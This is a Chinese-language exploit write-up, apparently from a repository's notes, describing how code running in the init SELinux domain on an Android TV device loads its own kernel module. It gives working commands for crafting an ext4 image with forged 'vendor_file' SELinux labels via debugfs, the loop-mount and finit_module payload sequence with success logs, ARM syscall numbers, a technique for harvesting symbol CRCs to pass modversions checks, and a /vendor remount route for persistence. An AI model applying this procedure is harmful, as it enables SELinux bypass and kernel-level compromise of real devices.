# 04 · 注入 payload：loop + 自造 ext4(带 xattr) → finit_module

## 要解决的问题

拿到 init 域后要 `finit_module` 加载自己的 `.ko`。直接 `open("/data/.../x.ko") + finit_module` 会发生：

- `finit_module(fd, ...)` 用 fd 打开的文件；
- LSM `security_kernel_read_file()` → SELinux 检查 **该文件 inode 的 label**；
  `/data` 下的文件是 `system_data_file`（或 data 类）→ 对 init 域不许可 `module_load`；
- 需要文件 label 是 **`u:object_r:vendor_file:s0`**（内核就是按 `vendor_file` 允许模块加载的）。

但 init 域**不能**在 `/vendor` 里创建/写文件（`vendor_file` 的 write/create 没给 init），
也不能在 `/data` 里 setxattr 成 `vendor_file`（xattr 也要检查）。

## 手法：自己在 ext4 镜像里把 inode 的 xattr 做好

1. 在 PC 上做一个 **4 MiB ext4** 镜像，里面放 `lcs_perm.ko`，然后 `debugfs` 给
   **镜像的根目录** 和 **ko 的 inode** 都加上
   `security.selinux=u:object_r:vendor_file:s0` 这个 xattr：

```
mke2fs -t ext4 -d root/ lcs_perm.img 4096
debugfs -w -R 'ea_set / security.selinux "u:object_r:vendor_file:s0"'
debugfs -w -R 'ea_set /lcs_perm.ko security.selinux "u:object_r:vendor_file:s0"'
e2fsck -fn lcs_perm.img      # 必须干净
```

2. 把它推到设备 `/data/diagnosis/lcs_perm.img`（TvService `cp`，`chmod 777` /data/diagnosis）。

3. init 域 payload（`exploit/recon70.c` 的 `recon_body`）：

```
fimg = open("/data/diagnosis/lcs_perm.img", O_RDONLY)          # → img1=11
for i in 0..7: fd = open("/dev/block/loopN")                  # 7:x brw 的 loop 设备
    ioctl(fd, LOOP_SET_FD=0x4C00, fimg)                       # → setfd=0
mount("/dev/block/loopN", "/metadata", "ext4", MS_RDONLY=1, 0)  # → mount=0
getxattr("/metadata/lcs_perm.ko", "security.selinux", buf, 56)   # → xattr=26 [u:object_r:vendor_file:s0]
kfd = open("/metadata/lcs_perm.ko", O_RDONLY)                    # → kofd=14
finit_module(kfd, "", 0)                                         # → finit_module=0
umount2("/metadata", 2) ; ioctl(loopfd, LOOP_CLR_FD=0x4C01) ; close all
```

**命中日志（P9B 文本）**：

```
img1=11 loop=0 setfd=0 mount=0 xattr=26 [u:object_r:vendor_file:s0] kofd=14 finit_module=0
```

- `img1=11`：image fd
- `loop=N`：用到的 loop 编号（0..7）
- `xattr=26` + 内容：读回的 `security.selinux` 正好是 `u:object_r:vendor_file:s0`（26 字节）
- `finit_module=0` → **模块加载成功**（`/proc/modules` 立刻多一行）

## 相关 syscall 号（arm）

| 调用 | nr | 参数 |
|---|---|---|
| `open` | 5 | (path, flags, mode) |
| `ioctl` | 54 | (fd, 0x4C00=LOOP_SET_FD, arg) |
| `mount` | 21 | (src, tgt, fstype, flags, data) |
| `umount2` | 52 | (target, flags=2=MNT_DETACH) |
| `getxattr` | 229 | (path, name, value, size) |
| `finit_module` | 379 | (fd, params, flags) |

## 为什么 `modversions` 下的 ko 能在设备上被接受

`CONFIG_MODVERSIONS=y` + `CONFIG_MODULE_SIG` 未开。vermagic 要逐字节对：

```
vermagic = 4.9.y SMP preempt mod_unload modversions ARMv7
```

并且每个导出符号的 CRC 要匹配：我们从设备上已有的 **30 个 .ko** 的 `__versions` 段里
**收割 803 条 CRC** 拼成 `Module.symvers`（见 `artifacts/lcs_device_symvers.txt`），
例：`module_layout=0x3e622b5c`、`printk=0x27e1a049`、`__aeabi_unwind_cpp_pr1=0x2e5810c6`、
`__symbol_get=0x868784cb`。kernel 4.9 的 `check_version` 失配也只是 warn（return 1），但还是要对上。

（build 细节看 `module/README.md`。）

## 踩过的坑

1. **`LD.SET.FD` 的 loop 设备选哪一个**：遍历 loop0..7 逐个 LOOP_SET_FD，取第一个成功的。
2. **`/metadata` 必须是个存在的挂载点**；`umount2(MNT_DETACH=2)` 不阻塞。
3. **镜像 4 MiB** 足够（ko 67 KB + 目录 + xattr）——太大没有必要；`e2fsck -fn` 必须过。
4. **xattr 的 root 目录也要**加（否则 `getxattr` 通过但遍历/打开时仍按旧 label）。
5. 第一次 module 测试用 `lcs_test.ko`（`finit_module=-22 EINVAL` 是正常：init 跑完就返回 0
   的模块被卸载后 `finit_module` 可能返回 EINVAL）；`lcs_res.ko` 驻留 → `finit_module=0` 且
   `/proc/modules` 出现 `lcs_res 16384 0 - Live 0x00000000 (O)`。
6. 模块加载完**地址列 0**（`/proc/modules` 的 Live 地址是 0，因为 `kptr_restrict=2`）。

## 备选：直接 remount /vendor

后来（持久化阶段）确认：init 域 **`mount -o remount,rw /vendor` 返回 0，write/create 也能成**。
所以也可以直接往 `/vendor` 里写 ko（`chcon vendor_file`），然后 `finit_module`。
**loop+ext4 版仍然值得留在仓库里**：它不依赖 `/vendor` 可写，在别的不允许 remount 的固件上也能用。
